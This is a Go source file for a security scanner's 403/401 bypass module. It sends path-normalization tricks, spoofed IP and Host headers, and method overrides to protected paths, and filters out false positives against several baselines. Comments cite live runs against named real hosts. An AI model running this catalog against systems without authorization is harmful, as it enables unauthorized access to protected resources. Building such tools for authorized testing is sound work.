// Package forbiddenbypass actively tries to get past a 403 (or 401)
// response found elsewhere in a scan (curated sensitive paths,
// certificate/key checks, tech-aware fuzzing), using the well-known
// class of path-normalization, header-spoofing, and method-swap
// techniques that real reverse-proxy/WAF/app-server access-control
// rules are commonly bypassed with -- the same catalog tools like
// dontgo403/403bypasser use, and the same idea as this project's own
// middlewarebypass check for CVE-2025-29927, generalized to any
// forbidden response rather than one specific framework CVE.
//
// "Did this actually get past the same block, or is the target just a
// soft-404/catch-all app that returns 200 for anything" has no generic
// answer, so every bypass attempt is judged against a real,
// independently-fetched random-nonexistent-path baseline (the same
// Baseline the rest of bbtool's "does this path exist" checks already
// use, via httpcheck.ResemblesBaseline) rather than trusting a 200
// status code alone. Only a response that (a) was genuinely blocked on
// a plain re-check and (b) comes back 200 with content that does NOT
// resemble the host's generic/soft-404 page is reported as
// Exploited=true.
package forbiddenbypass

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"io"
	"net/http"
	"net/url"
	"path"
	"regexp"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const SeverityHigh = "high"

// Finding is one observation or confirmed result from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// attemptSpec is one bypass technique to try: a request shape (method,
// URL, extra headers, optional Host-header override) plus a
// human-readable label for evidence.
type attemptSpec struct {
	label   string
	method  string
	url     string
	headers map[string]string
	// hostHeader, if set, overrides the Host header actually sent on
	// the wire -- distinct from headers because Go's http.Request
	// special-cases "Host" (Header.Set("Host", ...) has no effect on
	// what's sent; only req.Host does).
	hostHeader string
}

func httpClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

type response struct {
	status  int
	bodyLen int
	body    string
	rawReq  string
}

func fetch(ctx context.Context, method, targetURL string, headers map[string]string) (response, error) {
	return fetchWithHost(ctx, method, targetURL, headers, "")
}

func fetchWithHost(ctx context.Context, method, targetURL string, headers map[string]string, hostHeader string) (response, error) {
	req, err := http.NewRequestWithContext(ctx, method, targetURL, nil)
	if err != nil {
		return response{}, err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	if hostHeader != "" {
		req.Host = hostHeader
	}
	resp, err := httpClient(ctx).Do(req)
	if err != nil {
		return response{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return response{status: resp.StatusCode, bodyLen: len(body), body: string(body), rawReq: rawreq.Capture(req)}, nil
}

func isBlocked(status int) bool {
	return status == http.StatusForbidden || status == http.StatusUnauthorized
}

// siblingRandomURL returns a random, guaranteed-nonexistent URL sharing
// targetURL's own PARENT directory -- e.g. for ".../recovery/.env.example"
// this returns ".../recovery/bbtool-nonexistent-<hex>", not a root-level
// path. Used by techniqueSucceedsAgainstSibling below to tell a genuine
// per-resource bypass apart from a path-prefix-wide catch-all.
func siblingRandomURL(targetURL string) (string, bool) {
	u, err := url.Parse(targetURL)
	if err != nil {
		return "", false
	}
	b := make([]byte, 8)
	if _, err := rand.Read(b); err != nil {
		return "", false
	}
	siblingPath := path.Join(path.Dir(u.Path), "bbtool-nonexistent-"+hex.EncodeToString(b))
	return u.Scheme + "://" + u.Host + siblingPath, true
}

// techniqueSucceedsAgainstSibling re-applies a's own exact technique
// (found via its label, rebuilt fresh from buildAttempts so the
// transformation logic is never duplicated) against a random path that
// demonstrably does NOT exist, under the SAME parent directory as the
// real target -- not root, not even sharing just its extension (both
// already covered by baseline/extBaseline above).
//
// Found live (2026-10-28, login.innogames.de): a 403'd
// "/recovery/.env.example" "bypassed" via the backslash-separator
// technique into a 200 with real, distinct-looking content -- the
// site's own account-recovery page, NOT .env.example's content. The
// EXACT same technique against "/recovery\<anything-random>" (proven
// nonexistent) landed on that identical page too, and so did
// "/recovery\<a-different-random-string>" tried independently --
// proving the backslash immediately after "recovery" collapses the
// framework's own routing to the same parent page for ANY following
// text, a path-prefix-wide routing quirk having nothing to do with
// .env.example specifically. baseline/extBaseline (root-level) and
// homeBaseline (the real homepage, a DIFFERENT page on this host)
// never had a chance to catch this, because none of them probe the
// one thing that actually matters: this same parent directory, with
// this same technique.
func techniqueSucceedsAgainstSibling(ctx context.Context, targetURL string, a attemptSpec) bool {
	siblingURL, ok := siblingRandomURL(targetURL)
	if !ok {
		return false
	}
	siblingAttempts, err := buildAttempts(siblingURL)
	if err != nil {
		return false
	}
	for _, sa := range siblingAttempts {
		if sa.label != a.label {
			continue
		}
		resp, ferr := fetchWithHost(ctx, sa.method, sa.url, sa.headers, sa.hostHeader)
		if ferr != nil {
			return false
		}
		return resp.status == http.StatusOK && resp.bodyLen > 0 &&
			!looksLikeMethodListBody(resp.body) &&
			!httpcheck.LooksLikeBlockPage(resp.body) &&
			!httpcheck.LooksLikeClientRedirect(resp.body)
	}
	return false
}

// fetchOwnBaseline requests a random nonexistent path under rootURL
// through THIS package's own fetch() (32KB cap) rather than
// httpcheck.FetchBaseline (16KB cap) -- see the doc comment at this
// function's one call site in Confirm for why the two caps must match.
func fetchOwnBaseline(ctx context.Context, rootURL string) httpcheck.Baseline {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	randPath := "/bbtool-nonexistent-" + hex.EncodeToString(b)
	resp, err := fetch(ctx, http.MethodGet, rootURL+randPath, nil)
	if err != nil {
		return httpcheck.Baseline{}
	}
	return httpcheck.Baseline{Status: resp.status, Length: resp.bodyLen, Body: resp.body}
}

// methodListBodyRe matches a response body that's nothing but an HTTP
// method token or a comma/space-separated list of them (e.g.
// "GET, HEAD, PUT" or "GET,HEAD,OPTIONS."). This is exactly what a web
// framework's own auto-generated OPTIONS/method-discovery handler
// returns -- Express, among others, answers ANY registered route's
// OPTIONS request this way (with an Allow header carrying the same
// list) completely independently of whatever auth middleware gates
// that route's real GET/POST handler. A 200 here proves OPTIONS isn't
// blocked; it proves nothing about the actually-protected resource,
// since this body IS the entire response -- the real handler, and
// whatever it guards, was never reached.
var methodListBodyRe = regexp.MustCompile(`(?i)^(?:GET|HEAD|POST|PUT|PATCH|DELETE|OPTIONS|TRACE|CONNECT)(?:\s*,\s*(?:GET|HEAD|POST|PUT|PATCH|DELETE|OPTIONS|TRACE|CONNECT))*\.?$`)

func looksLikeMethodListBody(body string) bool {
	return methodListBodyRe.MatchString(strings.TrimSpace(body))
}

// upperLastSegment uppercases the final path segment, e.g. "/api/admin"
// -> "/api/ADMIN" -- some reverse-proxy access rules match a path
// case-sensitively while the app server behind them resolves routes
// case-insensitively (or vice versa).
func upperLastSegment(p string) string {
	idx := strings.LastIndex(p, "/")
	if idx < 0 || idx == len(p)-1 {
		return p
	}
	return p[:idx+1] + strings.ToUpper(p[idx+1:])
}

// buildAttempts enumerates every bypass technique to try against
// targetURL, in a fixed order: path-normalization variants first (the
// most commonly effective class against reverse-proxy path matching),
// then spoofed-origin headers, then HTTP method swaps.
func buildAttempts(targetURL string) ([]attemptSpec, error) {
	u, err := url.Parse(targetURL)
	if err != nil {
		return nil, err
	}
	base := u.Scheme + "://" + u.Host
	p := u.Path
	if p == "" {
		p = "/"
	}
	trimmed := strings.TrimSuffix(p, "/")

	// "appended fragment-looking suffix" (targetURL + "#") deliberately
	// excluded: a URL fragment is stripped client-side before any real
	// HTTP client builds the request line -- Go's own http.NewRequest/
	// Transport strips it too -- so this produced a byte-identical
	// request to the plain, already-blocked baseline and could never
	// prove a bypass. Same "proves nothing by construction" reasoning as
	// TRACE's exclusion below.
	pathVariants := []struct{ label, path string }{
		{"trailing slash", trimmed + "/"},
		{"double leading slash", "/" + strings.TrimPrefix(p, "/")},
		{"dot-segment prefix", "/./" + strings.TrimPrefix(p, "/")},
		{"dot-segment suffix", trimmed + "/."},
		{"uppercase last segment", upperLastSegment(p)},
		{"uppercase whole path", strings.ToUpper(p)},
		{"URL-encoded slash", strings.ReplaceAll(p, "/", "%2f")},
		{"Tomcat semicolon bypass", trimmed + "/..;/"},
		{"semicolon param on last segment", trimmed + ";/"},
		{"trailing dot", trimmed + "."},
		{"trailing %20", trimmed + "%20"},
		{"trailing %09", trimmed + "%09"},
		{"null byte suffix", trimmed + "%00"},
		{"appended slash-star", trimmed + "/*"},
		{"appended query string", p + "?"},
		{"URL-encoded dot-segment", "/%2e%2e/" + strings.TrimPrefix(p, "/")},
		{"double URL-encoded dot-segment", "/%252e%252e/" + strings.TrimPrefix(p, "/")},
		{"backslash separator", "/" + strings.ReplaceAll(strings.TrimPrefix(p, "/"), "/", "\\")},
		{"URL-encoded backslash separator", "/" + strings.ReplaceAll(strings.TrimPrefix(p, "/"), "/", "%5c")},
		{"overlong UTF-8 slash prefix (%c0%af)", "/%c0%af" + strings.TrimPrefix(p, "/")},
		{"overlong UTF-8 slash prefix (%c1%9c)", "/%c1%9c" + strings.TrimPrefix(p, "/")},
	}

	var attempts []attemptSpec
	for _, v := range pathVariants {
		attempts = append(attempts, attemptSpec{
			label: "path variant (" + v.label + ")", method: http.MethodGet, url: base + v.path,
		})
	}

	headerVariants := []struct {
		label  string
		header string
		value  string
	}{
		{"X-Original-URL", "X-Original-URL", p},
		{"X-Rewrite-URL", "X-Rewrite-URL", p},
		{"X-Forwarded-For: 127.0.0.1", "X-Forwarded-For", "127.0.0.1"},
		{"X-Forwarded-For: localhost", "X-Forwarded-For", "localhost"},
		{"X-Custom-IP-Authorization: 127.0.0.1", "X-Custom-IP-Authorization", "127.0.0.1"},
		{"X-Originating-IP: 127.0.0.1", "X-Originating-IP", "127.0.0.1"},
		{"X-Remote-IP: 127.0.0.1", "X-Remote-IP", "127.0.0.1"},
		{"X-Remote-Addr: 127.0.0.1", "X-Remote-Addr", "127.0.0.1"},
		{"X-Client-IP: 127.0.0.1", "X-Client-IP", "127.0.0.1"},
		{"True-Client-IP: 127.0.0.1", "True-Client-IP", "127.0.0.1"},
		{"X-Forwarded-Host: localhost", "X-Forwarded-Host", "localhost"},
		{"X-Host: localhost", "X-Host", "localhost"},
		{"X-Forwarded-Scheme: https", "X-Forwarded-Scheme", "https"},
		{"X-Forwarded-Proto: https", "X-Forwarded-Proto", "https"},
		{"X-Forwarded-Port: 443", "X-Forwarded-Port", "443"},
		{"Referer: same-origin", "Referer", base + "/"},
	}
	for _, v := range headerVariants {
		attempts = append(attempts, attemptSpec{
			label: "header variant (" + v.label + ")", method: http.MethodGet, url: targetURL,
			headers: map[string]string{v.header: v.value},
		})
	}

	// hostHeaderVariants spoof the Host header itself (distinct from
	// X-Forwarded-Host above, which some setups honor instead of --
	// not on top of -- the real Host) against a vhost/reverse-proxy
	// access rule keyed on hostname rather than path.
	for _, h := range []string{"localhost", "127.0.0.1", u.Host + ".localhost"} {
		attempts = append(attempts, attemptSpec{
			label: "Host header spoof (" + h + ")", method: http.MethodGet, url: targetURL, hostHeader: h,
		})
	}

	// TRACE deliberately excluded: RFC 7231 defines its response as the
	// server echoing the request itself back (Content-Type: message/http)
	// -- a 200 there NEVER means the underlying resource was reached, so
	// no baseline/content check could ever make it a valid signal here.
	// Found live: gdc-tech.com's /cgi-bin/ (403 on GET) "bypassed" via
	// TRACE, but the "200 with distinct content" was just bbtool's own
	// request echoed back, not /cgi-bin/'s real content.
	for _, m := range []string{http.MethodHead, http.MethodPost, http.MethodOptions, http.MethodPut} {
		attempts = append(attempts, attemptSpec{
			label: "method variant (" + m + ")", method: m, url: targetURL,
		})
	}
	// Lowercase method: some reverse-proxy access rules (e.g. nginx
	// limit_except) match the request method as an exact string and
	// fall through to "allow" for anything they don't recognize,
	// including a non-canonical casing of an otherwise-restricted verb.
	for _, m := range []string{"get", "head"} {
		attempts = append(attempts, attemptSpec{
			label: "lowercase method (" + m + ")", method: m, url: targetURL,
		})
	}
	// Method-override headers: send the (blocked) request as GET but
	// tell the app framework -- via a header several frameworks trust
	// for routing -- to treat it as a different verb, or vice versa;
	// a front-door ACL keyed on the real method can disagree with what
	// the app itself ends up routing.
	for _, h := range []string{"X-HTTP-Method-Override", "X-HTTP-Method", "X-Method-Override"} {
		attempts = append(attempts, attemptSpec{
			label: "method-override header (" + h + ": GET)", method: http.MethodPost, url: targetURL,
			headers: map[string]string{h: http.MethodGet},
		})
	}

	return attempts, nil
}

// Confirm actively tries to reproduce and bypass a 403/401 found
// elsewhere in the scan at targetURL. It re-fetches targetURL plainly
// first (the finding that triggered this call may be stale), and only
// tries bypass techniques if that re-check is still blocked.
//
// Only ever returns a non-empty Finding for a genuinely confirmed
// bypass (a real 403/401 was reproduced AND a technique got past it) --
// every other outcome (fetch error, no longer blocked on re-check, or
// blocked but nothing in the catalog got past it) returns Finding{} and
// is never listed. A report full of "tried, nothing found" entries for
// every blocked path a scan happens to touch is noise a client-facing
// report shouldn't carry.
func Confirm(ctx context.Context, targetURL string) Finding {
	base, err := url.Parse(targetURL)
	if err != nil {
		return Finding{}
	}
	rootURL := base.Scheme + "://" + base.Host

	plain, err := fetch(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return Finding{}
	}
	if !isBlocked(plain.status) {
		return Finding{}
	}

	// baseline is fetched via THIS package's own fetch() (32KB cap), not
	// httpcheck.FetchBaseline (16KB cap) -- found live (2026-10-05,
	// pos.eightsleep.com): that host's real homepage/SPA-catchall page is
	// ~19KB, so httpcheck.FetchBaseline silently truncated its captured
	// body to 16384 bytes while every bypass attempt below (captured
	// through THIS file's own fetch(), uncapped until 32KB) kept its
	// real, untruncated ~19KB length -- a length/content comparison
	// between a 16KB-truncated baseline and an untruncated candidate
	// response fails even when the two pages are actually identical,
	// exactly as already fixed for extBaseline below. Several
	// .git/.svn paths and backslash-separator variants got misreported
	// as confirmed bypasses this way when they'd really just landed on
	// the same soft-404/SPA-catchall page literally any nonexistent path
	// gets. Both baselines below now share this file's own 32KB cap so
	// the comparison is always apples-to-apples.
	baseline := fetchOwnBaseline(ctx, rootURL)
	// If the blocked path itself has a file extension (a 403'd
	// /admin/backup.zip or /config.json), also fetch a random-nonexistent
	// path sharing that SAME extension -- same fix as webenum's
	// CheckSensitivePaths/CheckCertificateFiles/fuzz.Fuzz: some targets
	// serve a completely different generic "not found" page for an
	// extension-shaped path than for the plain extensionless baseline
	// above, which several of the path-normalization bypass variants
	// (trailing slash, uppercase-last-segment, dot-segment prefix, ...)
	// preserve the extension through -- without this, that page could
	// pass the plain baseline check and get misreported as a bypass.
	var extBaseline response
	hasExtBaseline := false
	if ext := path.Ext(base.Path); ext != "" {
		// Fetched via this package's OWN fetch() (32KB cap), not
		// httpcheck.FetchExtensionBaseline (16KB cap) -- a real soft-404
		// page can easily exceed 16KB (the live one that motivated this
		// fix, on 1stopinstruction-statging.24livehost.com, was ~25KB),
		// and comparing a 16KB-truncated baseline against a bypass
		// response captured with THIS file's own 32KB cap would silently
		// break the length comparison on exactly the pages this fix
		// exists to catch.
		b := make([]byte, 8)
		_, _ = rand.Read(b)
		randPath := "/bbtool-nonexistent-" + hex.EncodeToString(b) + ext
		if resp, err := fetch(ctx, http.MethodGet, rootURL+randPath, nil); err == nil {
			extBaseline = resp
			hasExtBaseline = true
		}
	}
	// Also fetch the REAL homepage (not a random nonexistent path) --
	// several bypass techniques (header tricks like X-Original-URL,
	// path-normalization through a reverse proxy) commonly make the
	// proxy/framework fall through to its default route (status 200,
	// real distinct content -- definitely not soft-404-shaped) rather
	// than actually reaching the originally-blocked resource. Without
	// this separate check, landing on the homepage would pass the
	// soft-404 comparison above and get misreported as a confirmed
	// bypass.
	// Same 32KB-cap fix as baseline above -- httpcheck.FetchPath's 16KB
	// cap would truncate a real homepage/SPA body the same way.
	homeResp, homeErr := fetch(ctx, http.MethodGet, rootURL, nil)
	var homeBaseline httpcheck.Baseline
	if homeErr == nil {
		homeBaseline = httpcheck.Baseline{Status: homeResp.status, Length: homeResp.bodyLen, Body: homeResp.body}
	}

	attempts, err := buildAttempts(targetURL)
	if err != nil {
		return Finding{}
	}
	for _, a := range attempts {
		resp, err := fetchWithHost(ctx, a.method, a.url, a.headers, a.hostHeader)
		if err != nil {
			continue
		}
		if resp.status != http.StatusOK {
			continue
		}
		if resp.bodyLen == 0 {
			continue
		}
		if looksLikeMethodListBody(resp.body) {
			// Framework-level OPTIONS/method-discovery echo (see
			// methodListBodyRe's own doc comment) -- found live
			// (2026-10-05, api.eightsleep.com/v1/users/1): OPTIONS
			// returned HTTP 200 with a 14-byte body that was just
			// "GET, HEAD, PUT" (its own Allow header's value), never
			// the real resource the GET request was blocked on.
			continue
		}
		if httpcheck.LooksLikeBlockPage(resp.body) {
			// A WAF/app-level gate that deliberately returns 200 with its
			// own "access denied" page (rather than a real 401/403) is not
			// a bypass just because the status code looks unblocked -- the
			// same false-positive class middlewarebypass's looksRejected
			// check exists for.
			continue
		}
		if httpcheck.LooksLikeClientRedirect(resp.body) {
			// A raw fetch can see 200 + distinct-looking content that's
			// actually just a meta-refresh/JS-redirect interstitial -- a
			// real browser opening this URL gets bounced straight to
			// wherever it names (often the homepage or a login page)
			// before ever showing the "bypassed" content, so this isn't a
			// genuine bypass.
			continue
		}
		if httpcheck.ResemblesBaseline(resp.bodyLen, resp.body, baseline) {
			// Looks like the host's generic/soft-404 page, not the
			// actually-protected content -- don't report a bypass from
			// a technique that would "unlock" any random nonexistent
			// path just as easily.
			continue
		}
		if hasExtBaseline && httpcheck.ResemblesBaseline(resp.bodyLen, resp.body, httpcheck.Baseline{Status: extBaseline.status, Length: extBaseline.bodyLen, Body: extBaseline.body}) {
			// Same soft-404 check, but against a random path sharing the
			// blocked path's own extension -- catches a target that
			// serves a DIFFERENT generic not-found page for extension-
			// shaped paths than the plain baseline above.
			continue
		}
		if targetURL != rootURL && httpcheck.ResemblesBaseline(resp.bodyLen, resp.body, homeBaseline) {
			// Looks like the site's real homepage, not the actually-
			// blocked resource -- a proxy/header trick commonly makes
			// the request fall through to the default route instead of
			// genuinely reaching what was blocked; that's not a bypass.
			continue
		}
		if techniqueSucceedsAgainstSibling(ctx, targetURL, a) {
			// This exact technique also "succeeds" against a sibling path
			// under the same parent directory that is guaranteed not to
			// exist -- a path-prefix-wide catch-all/routing quirk, not a
			// bypass specific to the actually-blocked resource. See
			// techniqueSucceedsAgainstSibling's own doc comment for the
			// live false positive this closes.
			continue
		}

		// Re-verify the PLAIN (un-bypassed) request one more time, right
		// now, before trusting this candidate. baseline/extBaseline/
		// homeBaseline were all sampled once, up front, before this whole
		// ~40-attempt loop started; real elapsed time -- a request per
		// attempt, times however many attempts came before this one --
		// passes between that sampling and whichever attempt happens to
		// land a 200 first. A bot-challenge clearing or a rate-limit
		// window expiring could make the block appear to lift at roughly
		// that same moment, with nothing about THIS specific technique
		// actually responsible -- same false-positive shape already fixed
		// this same way in middlewarebypass.go's Confirm (fresh baseline
		// re-check right before confirmedFinding). Only a fresh re-check
		// that's STILL blocked right now makes this a reproducible bypass
		// rather than a coincidence.
		freshPlain, ferr := fetch(ctx, http.MethodGet, targetURL, nil)
		if ferr != nil || !isBlocked(freshPlain.status) {
			continue
		}
		return Finding{
			Title:     "403/401 bypass confirmed",
			Severity:  SeverityHigh,
			Exploited: true,
			Description: targetURL + " returns HTTP " + strconv.Itoa(plain.status) + " on a plain request, but using " +
				a.label + " returns HTTP 200 with content that doesn't match this host's generic/not-found page -- " +
				"the access control blocking this path can be bypassed this way.",
			Evidence: "Plain request: HTTP " + strconv.Itoa(plain.status) + ", " + strconv.Itoa(plain.bodyLen) + " byte body\n" +
				"Bypass (" + a.label + "): HTTP 200, " + strconv.Itoa(resp.bodyLen) + " byte body\n\n" +
				"Reproduce: " + reproduceCommand(a),
			URL: targetURL, RawRequest: resp.rawReq,
		}
	}

	return Finding{}
}

func reproduceCommand(a attemptSpec) string {
	cmd := "curl -i -X " + a.method
	for k, v := range a.headers {
		cmd += " -H \"" + k + ": " + v + "\""
	}
	if a.hostHeader != "" {
		cmd += " -H \"Host: " + a.hostHeader + "\""
	}
	cmd += " \"" + a.url + "\""
	return cmd
}
